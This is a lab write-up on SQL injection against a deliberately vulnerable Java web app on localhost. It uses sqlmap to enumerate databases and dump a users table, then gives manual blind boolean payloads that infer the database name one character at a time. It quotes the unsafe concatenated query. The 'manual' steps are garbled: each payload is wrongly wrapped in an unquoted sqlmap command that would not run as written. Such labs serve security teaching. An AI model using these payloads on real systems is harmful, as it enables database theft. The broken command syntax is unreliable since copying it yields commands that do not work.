### Lab3.1: SQL Injection Automated

**Step 1: Blind SQL Injection **

```http://localhost:8080/JavaVulnerableLab/vulnerability/sqli/download.jsp```

**Step 2: try to copy the link of the file**

```http://localhost:8080/JavaVulnerableLab/vulnerability/sqli/download.jsp?fileid=1```


**Step 3:**

```sqlmap -u http://localhost:8080/JavaVulnerableLab/vulnerability/sqli/download.jsp?fileid=1```

**Step 4:**

It will show all the vulnerable Points

**Step 5:**

```sqlmap -u http://localhost:8080/JavaVulnerableLab/vulnerability/sqli/download.jsp?fileid=1 --dbs```


**Step 6:**

```sqlmap -u http://localhost:8080/JavaVulnerableLab/vulnerability/sqli/download.jsp?fileid=1 -D abc --tables```

**Step 7:**

```sqlmap -u http://localhost:8080/JavaVulnerableLab/vulnerability/sqli/download.jsp?fileid=1 -D abc -T users --dump```


### Lab3.2: SQL Injection Manual

**Step 1:**

```sqlmap -u http://localhost:8080/JavaVulnerableLab/vulnerability/sqli/download.jsp?fileid=1```


**Step 2:**

```sqlmap -u http://localhost:8080/JavaVulnerableLab/vulnerability/sqli/download.jsp?fileid=3```

**Step 3:**

```sqlmap -u http://localhost:8080/JavaVulnerableLab/vulnerability/sqli/download.jsp?fileid=3'```

Show the Backend Code from the below file

```java
rs=stmt.executeQuery("select * from FilesList where fileid="+fileid);
```

**Step 4:**

```sqlmap -u http://localhost:8080/JavaVulnerableLab/vulnerability/sqli/download.jsp?fileid=1 and 1=2```

**Step 5:**

```sqlmap -u http://localhost:8080/JavaVulnerableLab/vulnerability/sqli/download.jsp?fileid=1 and substring(version(),1,1)=4```

**Step 6: We will identify the First Character of the Version of Database**

```sqlmap -u http://localhost:8080/JavaVulnerableLab/vulnerability/sqli/download.jsp?fileid=1 and substring(version(),1,1)=5```

**Step 7:**

```sqlmap -u http://localhost:8080/JavaVulnerableLab/vulnerability/sqli/download.jsp?fileid=1 and substring(version(),1,1)=4```

**Step 8:**

```sqlmap -u http://localhost:8080/JavaVulnerableLab/vulnerability/sqli/download.jsp?fileid=1 and char_length(database())=1```


```sqlmap -u http://localhost:8080/JavaVulnerableLab/vulnerability/sqli/download.jsp?fileid=1 and char_length(database())=2```

```sqlmap -u http://localhost:8080/JavaVulnerableLab/vulnerability/sqli/download.jsp?fileid=1 and char_length(database())=3```

**That Means Length of the Database is 3**


**Step 9:**

```sqlmap -u http://localhost:8080/JavaVulnerableLab/vulnerability/sqli/download.jsp?fileid=1 and substring(database(),1,1)='a'```

**That Means the First Character is A**

Now the Value from 1 to 2 

```sqlmap -u http://localhost:8080/JavaVulnerableLab/vulnerability/sqli/download.jsp?fileid=1 and substring(database(),2,1)='a'```

**That Means the Second Character is not A  and we need to find it using B**

```sqlmap -u http://localhost:8080/JavaVulnerableLab/vulnerability/sqli/download.jsp?fileid=1 and substring(database(),2,1)='b'```

**That Means the Second Character is B and lets find third Character**

```sqlmap -u http://localhost:8080/JavaVulnerableLab/vulnerability/sqli/download.jsp?fileid=1 and substring(database(),3,1)='c'```

If my Guess is Correct, it should be show download the file.

### SQL Injection Prevention using Simple Input Validation

In the Next Lab





